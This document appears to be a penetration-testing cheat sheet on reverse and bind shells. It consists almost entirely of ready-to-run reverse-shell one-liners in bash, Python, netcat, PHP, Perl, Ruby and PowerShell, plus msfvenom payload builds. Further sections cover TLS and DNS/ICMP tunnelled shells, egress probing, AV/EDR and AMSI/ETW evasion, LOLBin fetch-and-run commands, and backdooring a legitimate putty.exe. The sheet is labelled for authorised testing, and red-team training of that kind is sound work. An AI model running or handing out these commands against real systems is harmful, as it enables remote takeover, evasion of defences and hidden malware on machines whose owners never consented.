# Reverse & Bind Shells

Getting an interactive shell back from a target you've gained code execution on.

**Authorised testing only.**

---

## Start a listener (your machine)

```bash
nc -lvnp 4444                        # basic netcat listener
rlwrap nc -lvnp 4444                 # with readline (arrow keys/history)
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444   # upgrade-friendly listener
# or Metasploit multi/handler (see the Metasploit file)
```
Set `LHOST` = your IP, `LPORT` = your listener port in the payloads below.

## Bash / sh

```bash
bash -i >& /dev/tcp/LHOST/4444 0>&1
sh -i >& /dev/tcp/LHOST/4444 0>&1
0<&196;exec 196<>/dev/tcp/LHOST/4444; sh <&196 >&196 2>&196   # when the simple one is filtered
```

## Python

```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("LHOST",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```

## netcat

```bash
nc -e /bin/bash LHOST 4444                    # if -e is supported
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST 4444 >/tmp/f   # no -e
```

## PHP / Perl / Ruby

```bash
php -r '$s=fsockopen("LHOST",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
perl -e 'use Socket;$i="LHOST";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
ruby -rsocket -e 'c=TCPSocket.new("LHOST",4444);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PowerShell (Windows)

```powershell
powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('LHOST',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()};$c.Close()"
```

## msfvenom payloads (generate files)

```bash
# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=LHOST LPORT=4444 -f elf -o shell.elf
# Windows
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=LHOST LPORT=4444 -f exe -o met.exe
# Web shells
msfvenom -p php/reverse_php LHOST=LHOST LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=LHOST LPORT=4444 -f raw -o shell.jsp
msfvenom -p php/meterpreter/reverse_tcp LHOST=LHOST LPORT=4444 -f raw -o m.php
```

## Upgrade a dumb shell to a full TTY

```bash
# in the reverse shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'   # or python / script -qc /bin/bash /dev/null
# then background with Ctrl+Z, and on your machine:
stty raw -echo; fg
# back in the shell:
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 120
```

## Bind shell (listener on the target)

```bash
# target listens, you connect
nc -lvnp 4444 -e /bin/bash          # target
nc -nv TARGET 4444                  # you
```

> When nothing works, use a resource like **revshells.com** to generate a payload
> for the exact shell/encoding you need, and try HTTP/HTTPS (443) ports which
> egress filters often allow.

---

# Advanced

## Encrypted shells (evade plaintext IDS & blend with TLS)

```bash
# ncat with TLS
ncat --ssl -lvnp 443                                   # listener
ncat --ssl TARGET 443 -e /bin/bash                      # target (or mkfifo variant)
# socat with a self-signed cert, fully interactive PTY
openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 1 -subj "/CN=x"; cat k.pem c.pem > s.pem
socat OPENSSL-LISTEN:443,cert=s.pem,verify=0,fork -                      # listener
socat OPENSSL:ATTACKER:443,verify=0 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane   # target
```

## Fully interactive from the start (socat PTY)

```bash
# listener (upgradeable TTY in one step)
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# target
socat TCP:ATTACKER:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

## Egress discovery (pick a port that actually gets out)

```bash
# from the target, find an allowed outbound port before committing a payload
for p in 443 53 80 8080 22; do timeout 2 bash -c "echo >/dev/tcp/ATTACKER/$p" 2>/dev/null && echo "$p OK"; done
# 443 and 53 are the usual winners; run your listener there.
```

## Shells over DNS / ICMP (restrictive egress)

```bash
# DNS (only DNS leaves the network)
dnscat2-server mydomain.tld           # attacker (authoritative)
./dnscat2 mydomain.tld                 # target -> C2 over DNS
# ICMP
sudo icmpdoor -i eth0 -d ATTACKER      # or ptunnel-ng to tunnel TCP in ICMP
```

## msfvenom: formats, encoders, templates

```bash
# staged vs stageless (stageless survives flaky links / no stager)
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=IP LPORT=443 -f exe -o s.exe   # stageless
# encode + iterate (defeats trivial signatures; NOT real AV evasion on its own)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -e x64/xor_dynamic -i 5 -f exe -o s.exe
# embed into a legit binary so it still runs normally
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=IP LPORT=443 -x putty.exe -k -f exe -o putty_evil.exe
# raw shellcode for a custom loader
msfvenom -p linux/x64/exec CMD="id" -f elf -o x.elf
```

## AV / EDR evasion (concepts, authorised red-team only)

```text
- Signatures: encoders/iterations only dodge static sigs; modern AV emulates. Prefer
  custom loaders, in-memory execution, and known-good signed host binaries.
- AMSI (Windows): PowerShell/VBA are scanned via AMSI. Reflection-based AMSI patching
  and obfuscation are the usual bypasses; or avoid PowerShell entirely (C#, BOFs).
- ETW: unhook/patch to blind telemetry.
- Prefer stageless HTTPS payloads on 443 with a valid-looking cert + jittered C2.
- Execution-guardrails and sleep-obfuscation (e.g. in modern C2) reduce memory sigs.
```

## LOLBin execution (live off the land)

```text
Windows:  mshta http://IP/x.hta | rundll32 | regsvr32 /i:http://IP/x.sct scrobj.dll
          | msbuild evil.xml | installutil | wmic process call create
Linux:    at / cron, a SUID interpreter, or a GTFOBins binary you already have
```

## Catching & upgrading in Metasploit

```bash
# convert a dumb shell session into meterpreter
sessions -u 1
# or multi/handler with a matching stageless https payload (set ExitOnSession false, run -j)
```

---

<div align="center">

**Author / Gresa Hisa**

</div>
